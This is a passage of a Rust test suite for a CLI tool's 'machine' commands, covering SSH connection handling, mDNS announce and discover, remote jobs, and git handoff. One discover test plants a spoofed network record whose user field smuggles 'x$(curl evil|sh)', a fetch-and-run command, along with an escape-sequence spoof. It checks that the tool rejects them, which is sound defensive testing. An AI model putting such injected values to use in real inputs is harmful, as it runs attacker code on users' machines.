    let r = t.run(&["machine", "exec", "nope", "--", "agent", "sessions"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: no machine called nope (pulsar machine list)\n"));
    // a job's state from there: its own words and status
    t.set("FAR_JOB_STATUS", "3");
    let r = t.run(&["machine", "exec", "a", "--", "job", "wait", "j1"]);
    assert_eq!((r.status, r.out.as_str()), (3, "loss 0.4\n"));
    assert_eq!(far_runs(&t).last().unwrap(), r#"["job", "wait", "j1"]"#);
    t.run(&["--json", "machine", "exec", "a", "--", "job", "list"]);
    assert_eq!(far_runs(&t).last().unwrap(), r#"["job", "--json", "list"]"#);
}

#[test]
fn machine_connections_one_per_machine_kept_until_it_breaks_with_a_keepalive_in_the_users_runtime_folder_only() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    let o = t.lines("ssh.log.opts")[0].clone();
    let b64 = o.rsplit("printf %s ").next().unwrap().split(' ').next().unwrap();
    assert_eq!(
        o,
        format!(
            "ta| BatchMode=yes ConnectTimeout=5 ServerAliveInterval=15 ControlMaster=auto ControlPath={}/pulsar/ssh-%C ControlPersist=yes |bash -c \"$(printf %s {b64} | base64 -d)\"",
            t.s("run")
        )
    );
    assert_eq!(fs::metadata(t.p("run/pulsar")).unwrap().permissions().mode() & 0o777, 0o700);
    // nowhere private to keep it: not shared at all, never in /tmp
    t.set("XDG_RUNTIME_DIR", "/dev/null/none");
    t.run(&["machine", "add", "b", "tb"]);
    let o = t.lines("ssh.log.opts").last().unwrap().clone();
    assert!(o.starts_with("tb| BatchMode=yes ConnectTimeout=5 ServerAliveInterval=15 ControlPath=none |"), "{o}");
}

#[test]
fn machine_no_connect_an_open_connection_or_nothing_and_never_the_key() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    fs::remove_file(t.p("remotes/ta.open")).unwrap();
    fs::write(t.p("ssh.log.connects"), "").unwrap();
    fs::write(t.p("ssh.log"), "").unwrap();
    let r = t.run(&["machine", "--no-connect", "exec", "a", "--", "agent", "sessions"]);
    assert_eq!((r.status, r.err.as_str()), (255, "no open connection to ta\n"));
    let r = t.run(&["machine", "--no-connect", "shell", "a"]);
    assert_eq!((r.status, r.err.as_str()), (255, "no open connection to ta\n"));
    let r = t.run(&["machine", "--no-connect", "sessions", "--json"]);
    assert!(r.out.contains(r#"{"name":"a","ok":false,"why":"closed","error":"no open connection to ta"}"#), "{}", r.out);
    assert_eq!(t.connects(), 0, "it connected");
    assert_eq!(t.read("ssh.log"), "");
    fs::write(t.p("remotes/ta.open"), "").unwrap();
    fs::write(t.p("ssh.log.opts"), "").unwrap();
    let r = t.run(&["machine", "--no-connect", "exec", "a", "--", "agent", "sessions", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    // ssh takes the first of each option, and has these for the one it makes
    // itself when the shared one is out of room
    assert!(
        t.read("ssh.log.opts").starts_with("ta| ControlMaster=no IdentityAgent=none PubkeyAuthentication=no BatchMode=yes "),
        "{}",
        t.read("ssh.log.opts")
    );
}

#[test]
fn machine_sessions_a_refused_key_a_machine_away_and_a_closed_connection_are_told_apart() {
    let mut t = T::new();
    machine_env(&mut t);
    for m in ["cancel", "quit", "nokey", "many", "away", "reset"] {
        add_line(&t, &format!("{m}\t{m}\n"));
    }
    // as OpenSSH 10.5 prints them
    let errs = [
        ("cancel", "sign_and_send_pubkey: signing failed for ED25519 \"k.pub\" from agent: agent refused operation\nConnection closed by 10.0.0.2 port 22\n"),
        ("quit", "sign_and_send_pubkey: signing failed for ED25519 \"k.pub\" from agent: communication with agent failed\nConnection reset by 10.0.0.2 port 22\n"),
        ("nokey", "n@nokey: Permission denied (publickey).\n"),
        ("many", "Received disconnect from 10.0.0.2 port 22:2: Too many authentication failures\n"),
        ("away", "ssh: connect to host away port 22: Connection timed out\n"),
        ("reset", "kex_exchange_identification: read: Connection reset by peer\n"),
    ];
    for (m, e) in errs {
        fs::write(t.p(&format!("remotes/{m}.err")), e).unwrap();
    }
    let why = |out: &str| -> Vec<String> { out.split("\"why\":\"").skip(1).map(|s| s.split('"').next().unwrap().to_string()).collect() };
    let r = t.run(&["machine", "sessions", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(why(&r.out), ["refused", "refused", "refused", "refused", "unreachable", "unreachable"], "{}", r.out);
    assert!(r.out.contains(r#""name":"cancel","ok":false,"why":"refused","error":"Connection closed by 10.0.0.2 port 22""#));
    // held: not asked again, while the others still are
    fs::write(t.p("ssh.log.connects"), "").unwrap();
    let r = t.run(&["machine", "sessions", "--json", "--hold", "cancel", "--hold", "quit", "--hold", "nokey", "--hold", "many"]);
    let mut c = t.lines("ssh.log.connects");
    c.sort();
    assert_eq!(c, ["away", "reset"]);
    assert_eq!(why(&r.out), ["closed", "closed", "closed", "closed", "unreachable", "unreachable"], "{}", r.out);
    let r = t.run(&["machine", "sessions", "--nope"]);
    assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: {MACHINE_USAGE}\n")));
    assert_eq!(t.run(&["machine", "sessions", "--hold"]).status, 1);
}

// --hold's names are matched as written (bash quotes the name in its case
// pattern): a machine named * or [ab] in a hand-edited machines file is
// held only when it is the name given, and holds no other.
#[test]
fn machine_sessions_hold_matches_names_as_written_never_as_patterns() {
    let mut t = T::new();
    machine_env(&mut t);
    add_line(&t, "*\tta\n");
    add_line(&t, "b\ttb\n");
    add_line(&t, "[ab]\ttc\n");
    let held = |t: &T, hold: &str| -> Vec<String> {
        fs::write(t.p("ssh.log.connects"), "").unwrap();
        // none open: each one asked is a new connection
        for m in ["ta", "tb", "tc"] {
            let _ = fs::remove_file(t.p(&format!("remotes/{m}.open")));
        }
        let r = t.run(&["machine", "sessions", "--json", "--hold", hold]);
        assert_eq!(r.status, 0, "{}", r.all());
        let mut c = t.lines("ssh.log.connects");
        c.sort();
        c
    };
    assert_eq!(held(&t, "b"), ["ta", "tc"]);
    assert_eq!(held(&t, "[ab]"), ["ta", "tb"]);
    assert_eq!(held(&t, "*"), ["tb", "tc"]);
}

#[test]
fn machine_sessions_an_open_connection_is_only_used_and_only_sshs_own_failure_is_a_refused_key() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    fs::write(t.p("ssh.log.opts"), "").unwrap();
    t.stub("far2", "#!/bin/sh\necho \"cat: x: Permission denied (os error 13)\" >&2\nexit 1\n");
    let far2 = t.s("stub/far2");
    t.set("PULSAR_REMOTE_CLI", &far2);
    let r = t.run(&["machine", "sessions", "--json"]);
    assert!(r.out.contains(r#""why":"unreachable","error":"cat: x: Permission denied (os error 13)""#), "{}", r.out);
    assert!(t.read("ssh.log.opts").contains(" IdentityAgent=none "));
    fs::remove_file(t.p("remotes/ta.open")).unwrap();
    let r = t.run(&["machine", "sessions", "--json"]);
    assert!(r.out.contains(r#""why":"unreachable""#), "{}", r.out);
}

#[test]
fn machine_sessions_a_connection_with_no_room_for_another_session_is_full_not_closed_or_a_refused_key() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    fs::write(t.p("remotes/ta.full"), "").unwrap();
    let r = t.run(&["machine", "sessions", "--json"]);
    assert!(r.out.contains(r#""why":"full""#), "{}", r.out);
    let r = t.run(&["machine", "--no-connect", "exec", "a", "--", "agent", "sessions"]);
    assert_eq!(r.status, 255);
    assert_eq!(
        r.err,
        "ta: Permission denied (publickey).\nthe connection to ta is full: close a terminal or shell on it to open another (sshd allows 10 unless its MaxSessions says more)\n"
    );
}

#[test]
fn machine_remove_and_add_with_a_new_target_end_the_connection_unless_another_machine_has_it() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "a", "ta"]);
    t.run(&["machine", "add", "b", "ta"]);
    assert!(t.p("remotes/ta.open").exists(), "adding a second closed it");
    t.run(&["machine", "remove", "a"]);
    assert!(t.p("remotes/ta.open").exists(), "closed the one b uses");
    t.run(&["machine", "add", "b", "tb"]);
    assert!(!t.p("remotes/ta.open").exists(), "kept the old target's open");
    t.run(&["machine", "remove", "b"]);
    assert!(!t.p("remotes/tb.open").exists(), "kept the removed machine's open");
}

#[test]
fn machine_check_each_machines_pulsar_release_and_its_installed_agents_or_why_it_cant_be_reached() {
    let mut t = T::new();
    machine_env(&mut t);
    assert_eq!(t.run(&["machine", "check"]).out, "no machines\n");
    assert_eq!(t.run(&["machine", "check", "--json"]).out, "[]\n");
    t.run(&["machine", "add", "a", "ta"]);
    add_line(&t, "down\tdown\n");
    let r = t.run(&["machine", "check", "--json"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert_eq!(
        r.out,
        concat!(
            r#"[{"name":"a","target":"ta","reachable":true,"release":"26.9.1","version":"44.20260805.0","variant":"vanilla","gpu":"NVIDIA","agents":["claude","agy"]},"#,
            r#"{"name":"down","target":"down","reachable":false,"error":"ssh: connect to host down port 22: No route to host"}]"#,
            "\n"
        )
    );
    let r = t.run(&["machine", "check"]);
    assert_eq!(
        r.out,
        "a     ta    Pulsar 26.9.1 (44.20260805.0)                                     claude agy\ndown  down  unreachable: ssh: connect to host down port 22: No route to host\n"
    );
    // one machine by name; an answer that isn't JSON is no Pulsar
    t.set("FAR_MANIFEST", "not json");
    let r = t.run(&["machine", "check", "a", "--json"]);
    assert_eq!(r.out, "[{\"name\":\"a\",\"target\":\"ta\",\"reachable\":false,\"error\":\"not json\"}]\n");
    let r = t.run(&["machine", "check", "nope"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: no machine called nope (pulsar machine list)\n"));
    assert_eq!(t.run(&["machine", "check", "a", "b"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
}

fn announce_env(t: &mut T) {
    t.stub(
        "systemctl",
        "#!/bin/sh\necho \"systemctl $*\" >> \"$LOG\"\ncase \"$*\" in *is-active*pulsar-announce*) [ -f \"$LOG.on\" ] ;; *enable*) touch \"$LOG.on\" ;; *disable*) rm -f \"$LOG.on\" ;; *is-active*sshd*) exit 0 ;; esac\n",
    );
    t.stub("avahi-publish", "#!/bin/sh\necho \"avahi-publish $*\" >> \"$LOG\"\n");
    t.stub("hostname", "#!/bin/sh\n[ \"$*\" = -s ] && echo Lap\n");
    let (log, m) = (t.s("calls"), t.s("machines"));
    t.set("LOG", &log);
    t.set("PULSAR_MACHINES", &m);
}

#[test]
fn machine_announce_off_unless_turned_on_a_user_service_what_it_publishes_discover_lists_whos_announcing() {
    let mut t = T::new();
    announce_env(&mut t);
    t.stub(
        "avahi-browse",
        concat!(
            "#!/bin/sh\necho \"avahi-browse $*\" >> \"$LOG\"\n",
            "echo '=;e1;IPv6;Pulsar on desk;_pulsar._tcp;local;desk.local;fe80::1;22;\"user=nick\" \"host=desk\" \"release=26.11.2\" \"ssh=on\"'\n",
            "echo '=;e1;IPv4;Pulsar on desk;_pulsar._tcp;local;desk.local;10.0.0.5;22;\"user=nick\" \"host=desk\" \"release=26.11.2\" \"ssh=on\"'\n",
            "echo '+;e1;IPv4;Pulsar on gone;_pulsar._tcp;local'\n",
            "echo '=;e1;IPv4;Pulsar on lap;_pulsar._tcp;local;lap.local;10.0.0.6;22;\"user=n\" \"host=lap\" \"release=26.11.1\" \"ssh=off\"'\n",
            "echo '=;e1;IPv4;Pulsar on new;_pulsar._tcp;local;new.local;10.0.0.7;22;\"user=n\" \"host=new\" \"release=dev\" \"ssh=on\"'\n",
        ),
    );
    assert_eq!(t.run(&["--json", "machine", "announce"]).out, "{\"announce\":\"off\"}\n");
    assert_eq!(t.run(&["machine", "announce", "status"]).out, "announce off\n");
    let r = t.run(&["machine", "announce", "on"]);
    assert_eq!(r.out, "other Pulsar machines on this network can find this one now (pulsar machine announce off stops it)\n");
    assert!(t.lines("calls").contains(&"systemctl --user enable --now pulsar-announce.service".to_string()));
    assert_eq!(t.run(&["--json", "machine", "announce"]).out, "{\"announce\":\"on\"}\n");
    assert_eq!(t.run(&["machine", "announce", "off"]).out, "this machine is no longer announced\n");
    assert!(t.lines("calls").contains(&"systemctl --user disable --now pulsar-announce.service".to_string()));
    let r = t.run(&["machine", "announce", "maybe"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: usage: pulsar machine announce [on|off|status]\n"));
    // a service that won't start is said
    t.stub("systemctl", "#!/bin/sh\nexit 1\n");
    let r = t.run(&["machine", "announce", "on"]);
    assert_eq!(r.err, "pulsar: could not start pulsar-announce.service (systemctl --user status pulsar-announce.service)\n");
    announce_env(&mut t);
    // what the service publishes: who, which machine, its release, whether SSH is on
    let r = t.run(&["machine", "announce", "--run"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let me = String::from_utf8(t.cmd(t.p("tools/id"), &["-un"]).output().unwrap().stdout).unwrap();
    assert!(
        t.lines("calls").contains(&format!("avahi-publish -s Pulsar on Lap _pulsar._tcp 22 user={} host=Lap release=dev ssh=on", me.trim())),
        "{}",
        t.read("calls")
    );
    // discover: one per machine, IPv4 first; added or not; this one marked
    fs::write(t.p("machines"), "desk\tnick@desk.local\n").unwrap();
    let r = t.run(&["--json", "machine", "discover"]);
    assert_eq!(
        r.out,
        concat!(
            r#"[{"name":"desk","mdns":"desk.local","address":"10.0.0.5","user":"nick","release":"26.11.2","ssh":true,"target":"nick@desk.local","self":false,"added":true},"#,
            r#"{"name":"lap","mdns":"lap.local","address":"10.0.0.6","user":"n","release":"26.11.1","ssh":false,"target":"n@lap.local","self":true,"added":false},"#,
            r#"{"name":"new","mdns":"new.local","address":"10.0.0.7","user":"n","release":"dev","ssh":true,"target":"n@new.local","self":false,"added":false}]"#,
            "\n"
        )
    );
    assert!(t.lines("calls").contains(&"avahi-browse -rtp _pulsar._tcp".to_string()));
    let r = t.run(&["machine", "discover"]);
    assert_eq!(
        r.out,
        "desk  nick@desk.local  Pulsar 26.11.2  added\nlap   n@lap.local      Pulsar 26.11.1  (this machine)\nnew   n@new.local      Pulsar dev      pulsar machine add new n@new.local\n"
    );
    // nobody announcing
    t.stub("avahi-browse", "#!/bin/sh\nexit 1\n");
    assert_eq!(t.run(&["machine", "discover"]).out, "no Pulsar machines announcing on this network (pulsar machine announce on, on each)\n");
    assert_eq!(t.run(&["--json", "machine", "discover"]).out, "[]\n");
    fs::remove_file(t.p("stub/avahi-browse")).unwrap();
    assert_eq!(t.run(&["machine", "discover"]).err, "pulsar: avahi-browse is missing\n");
    fs::remove_file(t.p("stub/avahi-publish")).unwrap();
    assert_eq!(t.run(&["machine", "announce", "--run"]).err, "pulsar: required tool not found: avahi-publish\n");
}

#[test]
fn machine_discover_only_plain_user_and_host_names_one_row_per_mdns_host_named_for_it() {
    let mut t = T::new();
    announce_env(&mut t);
    t.stub(
        "avahi-browse",
        concat!(
            "#!/bin/sh\n",
            "echo '=;e1;IPv4;Pulsar on desk;_pulsar._tcp;local;desk.local;10.0.0.5;22;\"user=nick\" \"host=desk\" \"release=26.11.2\" \"ssh=on\"'\n",
            "echo '=;e1;IPv4;evil;_pulsar._tcp;local;evil.local;10.0.0.9;22;\"user=x$(curl evil|sh)\" \"host=evil\" \"ssh=on\"'\n",
            "echo '=;e1;IPv4;spoof;_pulsar._tcp;local;spoof.local;10.0.0.8;22;\"user=n\" \"host=desk\" \"release=\\x1b[2J26.11.2\" \"ssh=on\"'\n",
            "echo '=;e1;IPv4;bad host;_pulsar._tcp;local;b@d.local;10.0.0.7;22;\"user=n\" \"host=b@d\" \"ssh=on\"'\n",
        ),
    );
    let r = t.run(&["--json", "machine", "discover"]);
    assert_eq!(
        r.out,
        concat!(
            r#"[{"name":"desk","mdns":"desk.local","address":"10.0.0.5","user":"nick","release":"26.11.2","ssh":true,"target":"nick@desk.local","self":false,"added":false},"#,
            r#"{"name":"spoof","mdns":"spoof.local","address":"10.0.0.8","user":"n","release":null,"ssh":true,"target":"n@spoof.local","self":false,"added":false}]"#,
            "\n"
        )
    );
}

#[test]
fn machine_wait_a_connection_that_drops_is_waited_out_the_jobs_own_end_is_the_result() {
    let mut t = T::new();
    machine_env(&mut t);
    t.set("PULSAR_MACHINE_RETRY", "0");
    t.set("FAR_JOB_STATUS", "4");
    t.run(&["machine", "add", "box", "box"]);
    // the far side: ssh fails twice (255), then the job's answer, exit 4
    fs::write(t.p("n"), "0\n").unwrap();
    let body = format!(
        "#!/bin/bash\nl=\"$*\"; b=${{l#*%s }}; b=${{b%% |*}}; d=$(printf %s \"$b\" | base64 -d 2>/dev/null)\ncase \"$d\" in *\" job wait \"*) c=$(cat {n}); echo $((c + 1)) > {n}; [ \"$c\" -ge 2 ] || exit 255 ;; esac\nexec {ssh} \"$@\"\n",
        n = t.s("n"),
        ssh = t.s("stub/ssh")
    );
    t.stub("flaky", &body);
    let flaky = t.s("stub/flaky");
    t.set("PULSAR_SSH", &flaky);
    let r = t.run(&["machine", "wait", "box", "train"]);
    assert_eq!((r.status, r.out.as_str()), (4, "loss 0.4\n"), "{}", r.all());
    assert_eq!(t.read("n"), "3\n");
    let r = t.run(&["machine", "wait", "box", "../x"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: usage: pulsar machine wait <machine> <job>\n"));
    let r = t.run(&["machine", "wait", "nope", "j"]);
    assert_eq!(r.err, "pulsar: no machine called nope (pulsar machine list)\n");
}

#[test]
fn machine_shell_a_login_shell_there_in_the_folder_asked_for_spaces_and_quotes_too_else_its_home() {
    let mut t = T::new();
    machine_env(&mut t);
    t.run(&["machine", "add", "box", "box"]);
    t.stub("fakeshell", "#!/bin/sh\nprintf \"shell in %s with %s\\n\" \"$PWD\" \"$*\"\n");
    let fake = t.s("stub/fakeshell");
    t.set("SHELL", &fake);
    let d = t.s("remotes/box/it's a dir");
    fs::create_dir_all(&d).unwrap();
    let r = t.run(&["machine", "shell", "box", "--dir", &d]);
    assert_eq!((r.status, r.out.clone()), (0, format!("shell in {d} with -l\n")), "{}", r.all());
    // no terminal here, none asked for there
    assert!(t.read("ssh.log").contains("box|tty=0|sh -c "), "{}", t.read("ssh.log"));
    // no folder, or one that isn't there: its home
    let home = t.s("remotes/box");
    assert_eq!(t.run(&["machine", "shell", "box", "--dir", "/no/such/dir"]).out, format!("shell in {home} with -l\n"));
    assert_eq!(t.run(&["machine", "shell", "box"]).out, format!("shell in {home} with -l\n"));
    let r = t.run(&["machine", "shell", "nope"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: no machine called nope (pulsar machine list)\n"));
    assert_eq!(t.run(&["machine", "shell", "box", "--bogus"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
}

#[test]
fn machine_receive_only_a_path_under_home_never_over_a_folder_that_isnt_a_repository() {
    let mut t = T::new();
    machine_env(&mut t);
    for bad in ["/etc", "../x", "a/../../b", "-x", ""] {
        let r = t.run(&["machine", "receive", bad]);
        assert_eq!(
            (r.status, r.err.as_str()),
            (1, "pulsar: usage: pulsar machine receive <path under home> [--checkout <branch>]\n"),
            "took '{bad}'"
        );
    }
    fs::create_dir_all(t.p("home/full")).unwrap();
    fs::write(t.p("home/full/f"), "x").unwrap();
    let r = t.run(&["machine", "receive", "full"]);
    assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: {} is there and isn't a git repository\n", t.s("home/full"))));
    let r = t.run(&["machine", "receive", "--snapshot", "-x"]);
    assert_eq!(r.err, "pulsar: usage: pulsar machine receive --snapshot <session>\n");
    let sessions = t.s("sessions");
    t.set("PULSAR_AGENT_SESSIONS", &sessions);
    let r = t.run(&["machine", "receive", "--snapshot", "nope"]);
    assert_eq!(r.err, "pulsar: no session called nope here\n");
    fs::create_dir_all(t.p("sessions")).unwrap();
    fs::write(t.p("sessions/s1.session"), "agent=claude\ndir=/no/such/dir\n").unwrap();
    assert_eq!(t.run(&["machine", "receive", "--snapshot", "s1"]).err, "pulsar: s1's folder /no/such/dir is gone\n");
    let r = t.run(&["machine", "receive", "x", "--checkout", "-b"]);
    assert_eq!(r.err, "pulsar: --checkout takes a branch\n");
    if !have_git(&t) {
        return;
    }
    let r = t.run(&["machine", "receive", "fresh/one"]);
    assert_eq!(r.out, format!("{}\n", t.s("home/fresh/one")), "{}", r.all());
    assert!(t.p("home/fresh/one/.git").is_dir());
    let r = t.run(&["machine", "receive", "fresh/one", "--checkout", "nope"]);
    assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: no branch nope in {}\n", t.s("home/fresh/one"))));
}

#[test]
fn machine_help_and_an_unknown_subcommand() {
    let t = T::new();
    assert_eq!(t.run(&["machine", "--help"]).out, format!("{MACHINE_USAGE}\n"));
    assert_eq!(t.run(&["machine", "--no-connect", "-h"]).out, format!("{MACHINE_USAGE}\n"));
    assert_eq!(t.run(&["help", "machine"]).out, format!("{MACHINE_USAGE}\n"));
    let r = t.run(&["machine", "bogus"]);
    assert_eq!((r.status, r.err.clone()), (1, format!("pulsar: {MACHINE_USAGE}\n")));
    // ported: nothing handed to the bash
    assert_eq!(t.sh_log(), "");
    assert_eq!(t.run(&["machine", "--help"]).out, format!("{MACHINE_USAGE}\n"));
}

// --- the cases that hand work over by git: only where there is a git ---

fn have_git(t: &T) -> bool {
    let ok = t.p("tools/git").exists();
    if !ok {
        eprintln!("no git here: the git half of this case is left out");
    }
    ok
}

/// a project at home/proj: one commit, a change and a new file not committed
fn handoff_repo(t: &mut T) -> PathBuf {
    for (k, v) in [("GIT_AUTHOR_NAME", "t"), ("GIT_AUTHOR_EMAIL", "t@t"), ("GIT_COMMITTER_NAME", "t"), ("GIT_COMMITTER_EMAIL", "t@t")] {
        t.set(k, v);
    }
    let p = t.p("home/proj");
    fs::create_dir_all(&p).unwrap();
    git_do(t, &p, &["init", "-q"]);
    fs::write(p.join("README"), "first\n").unwrap();
    git_do(t, &p, &["add", "README"]);
    git_do(t, &p, &["commit", "-qm", "first"]);
    fs::write(p.join("README"), "first\nchanged\n").unwrap();
    fs::write(p.join("new.txt"), "new\n").unwrap();
    p
}

fn git_do(t: &T, dir: &Path, args: &[&str]) {
    let st = t.cmd(t.p("tools/git"), args).current_dir(dir).stdout(Stdio::null()).stderr(Stdio::null()).status().unwrap();
    assert!(st.success(), "git {args:?}");
}

fn git_out(t: &T, dir: &Path, args: &[&str]) -> String {
    let o = t.cmd(t.p("tools/git"), args).current_dir(dir).output().unwrap();
    String::from_utf8_lossy(&o.stdout).trim_end().to_string()
}

#[test]
fn machine_job_your_work_as_it_stands_to_the_same_project_there_run_in_a_worktree() {
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    t.run(&["machine", "add", "box", "box"]);
    let p = handoff_repo(&mut t);
    let r = t.run_in(&p, &["machine", "job", "box", "--name", "j1", "--", "sh", "-c", "cat README new.txt; exit 3"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let far = t.p("remotes/box/proj");
    assert_eq!(r.out, format!("j1 is running on box in {}/.worktrees/job-j1\n", far.display()));
    assert_eq!(
        far_runs(&t).last().unwrap(),
        &format!(r#"["job", "run", "--name", "j1", "--dir", "{}/.worktrees/job-j1", "--", "sh", "-c", "cat README new.txt; exit 3"]"#, far.display())
    );
    // there: its own branch, the uncommitted work as one commit on top of yours
    assert_eq!(git_out(&t, &far, &["log", "--format=%s", "job-j1"]), "Work in progress, handed to box by Pulsar\nfirst");
    assert_eq!(fs::read_to_string(far.join(".worktrees/job-j1/new.txt")).unwrap(), "new\n");
    assert!(fs::read_to_string(far.join(".git/info/exclude")).unwrap().lines().any(|l| l == "/.worktrees/"));
    // here: as it was
    assert_eq!(git_out(&t, &p, &["status", "--short"]), " M README\n?? new.txt");
    assert_eq!(git_out(&t, &p, &["log", "--oneline"]).lines().count(), 1);
    // git went over the same connection, with the same keepalive
    let o = t.lines("ssh.log.opts").into_iter().find(|l| l.contains("git-receive-pack")).unwrap();
    assert!(
        o.contains(" ControlPersist=yes ") && o.contains(" ServerAliveInterval=15 ") && o.contains(&format!(" ControlPath={}/pulsar/ssh-%C ", t.s("run"))),
        "{o}"
    );
    // the same name again, for other work, is a branch that's there already
    fs::write(p.join("README"), "first\nchanged\nmore\n").unwrap();
    let r = t.run_in(&p, &["machine", "job", "box", "--name", "j1", "--", "true"]);
    assert_eq!((r.status, r.err.as_str()), (1, "pulsar: box has a branch job-j1 already: pick another --name\n"));
    let r = t.run_in(&p, &["machine", "job", "box", "--name", "a b", "--", "true"]);
    assert_eq!(r.err, "pulsar: a job's name is letters, digits, - and _: 'a b'\n");
    let r = t.run_in(&p, &["machine", "job", "box", "--notify", "x;y", "--", "true"]);
    assert_eq!(r.err, "pulsar: --notify is a session's name here\n");
    assert_eq!(t.run_in(&p, &["machine", "job", "box", "true"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
    // a name from the command when none is given
    let r = t.run_in(&p, &["machine", "job", "box", "--", "/bin/Train.sh", "x"]);
    assert!(r.out.starts_with("train-sh-"), "{}", r.all());
    // a project outside your home has no place there
    let out = t.p("outside");
    fs::create_dir_all(&out).unwrap();
    git_do(&t, &out, &["init", "-q"]);
    git_do(&t, &out, &["commit", "-q", "--allow-empty", "-m", "x"]);
    let r = t.run_in(&out, &["machine", "job", "box", "--", "true"]);
    assert_eq!(
        (r.status, r.err.clone()),
        (1, format!("pulsar: {} is not under your home, where the other machine would put it too\n", out.display()))
    );
    // and outside a repository: said, nothing sent
    let r = t.run_in(&t.p("home"), &["machine", "job", "box", "--", "true"]);
    assert_eq!(r.err, format!("pulsar: {} is not in a git repository: work goes to another machine by git\n", t.s("home")));
}

#[test]
fn machine_job_notify_a_job_here_waits_on_that_one() {
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    job_env(&mut t);
    t.run(&["machine", "add", "box", "box"]);
    let p = handoff_repo(&mut t);
    let r = t.run_in(&p, &["machine", "job", "box", "--name", "t1", "--notify", "me", "--", "true"]);
    assert_eq!(r.status, 0, "{}", r.all());
    assert!(r.out.ends_with("me hears how it ends\n"), "{}", r.out);
    t.wait_done("box-t1");
    let rec = t.read("jobs/box-t1.job");
    let front = fs::canonicalize(BIN).unwrap();
    let f = front.display().to_string();
    assert!(rec.contains(&format!("command={f} machine wait box t1\n")), "{rec}");
    assert!(rec.contains("\nnotify=me\n"), "{rec}");
}

#[test]
fn machine_run_the_work_to_a_branch_named_for_the_session_there_and_the_agent_started_on_it_in_a_worktree() {
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    t.run(&["machine", "add", "box", "box"]);
    let p = handoff_repo(&mut t);
    let far = t.p("remotes/box/proj");
    // no terminal here: the prompt is staged there, through agent send
    let r = t.run_in(&p, &["machine", "run", "box", "claude", "--name", "s1", "--prompt", "train it", "--sandbox"]);
    assert_eq!(r.status, 0, "{}", r.all());
    let short = git_out(&t, &far, &["rev-parse", "--short", "s1"]);
    assert_eq!(
        r.out,
        format!("s1 is running on box, on its branch s1 (your work as of {short})\nits first message is staged there, not sent: the user pastes it in from the Agents app\nAgents shows it as s1@box; pulsar machine fetch box s1 brings its branch back\n")
    );
    assert_eq!(
        far_runs(&t).last().unwrap(),
        &format!(r#"["agent", "run", "claude", "--tmux", "s1", "--new", "--dir", "{}", "--worktree", "--sandbox"]"#, far.display())
    );
    let front = fs::canonicalize(BIN).unwrap();
    assert_eq!(t.sh_log(), format!("front={}\narg=agent\narg=send\narg=s1@box\narg=--from\narg=\narg=--\narg=train it\n", front.display()));
    assert_eq!(git_out(&t, &far, &["show", "s1:new.txt"]), "new");
    assert!(!t.read("ssh.log").contains("tty=1"));
    // asked by an agent's session: from it
    fs::write(t.p("sh.log"), "").unwrap();
    let rec = t.s("rec/me.session");
    t.set("PULSAR_SESSION_RECORD", &rec);
    t.run_in(&p, &["machine", "run", "box", "claude", "--name", "s2", "--prompt", "--json"]);
    assert_eq!(t.sh_log(), format!("front={}\narg=agent\narg=send\narg=s2@box\narg=--from\narg=me\narg=--\narg=--json\n", front.display()));
    t.unset("PULSAR_SESSION_RECORD");
    // a name from the prompt when none is given
    let r = t.run_in(&p, &["machine", "run", "box", "claude", "--prompt", "Train the model now please"]);
    assert!(r.out.starts_with("train-the-model-"), "{}", r.all());
    // no prompt: nothing staged
    fs::write(t.p("sh.log"), "").unwrap();
    let r = t.run_in(&p, &["machine", "run", "box", "claude", "--name", "s3"]);
    assert_eq!(r.out.lines().count(), 2, "{}", r.out);
    assert_eq!(t.sh_log(), "");
    // a staging that fails is said, and the run stands
    t.stub("pulsar-sh", "#!/bin/sh\nexit 1\n");
    let r = t.run_in(&p, &["machine", "run", "box", "claude", "--name", "s4", "--stage", "--prompt", "x"]);
    assert_eq!(r.status, 0);
    assert!(r.out.contains("\nits first message could not be staged there; nothing was sent\n"), "{}", r.out);
    assert_eq!(t.run_in(&p, &["machine", "run", "box", "-x"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
    assert_eq!(t.run_in(&p, &["machine", "run", "box"]).err, format!("pulsar: {MACHINE_USAGE}\n"));
    let r = t.run_in(&p, &["machine", "run", "box", "claude", "--name", "a.b"]);
    assert_eq!(r.err, "pulsar: a session's name is letters, digits, - and _: 'a.b'\n");
    // outside a repository: said (once for the name it would have, once for the work), nothing sent
    let r = t.run_in(&t.p("home"), &["machine", "run", "box", "claude"]);
    let said = format!("pulsar: {} is not in a git repository: work goes to another machine by git\n", t.s("home"));
    assert_eq!((r.status, r.err.clone()), (1, format!("{said}{said}")));
}

#[test]
fn machine_fetch_a_sessions_branch_there_its_uncommitted_work_on_top_as_machine_session_here_your_checkout_left_alone() {
    let mut t = T::new();
    machine_env(&mut t);
    if !have_git(&t) {
        return;
    }
    t.run(&["machine", "add", "box", "box"]);
    let p = handoff_repo(&mut t);
    fs::create_dir_all(p.join("sub")).unwrap();
    fs::write(p.join("sub/deep.txt"), "deep\n").unwrap();
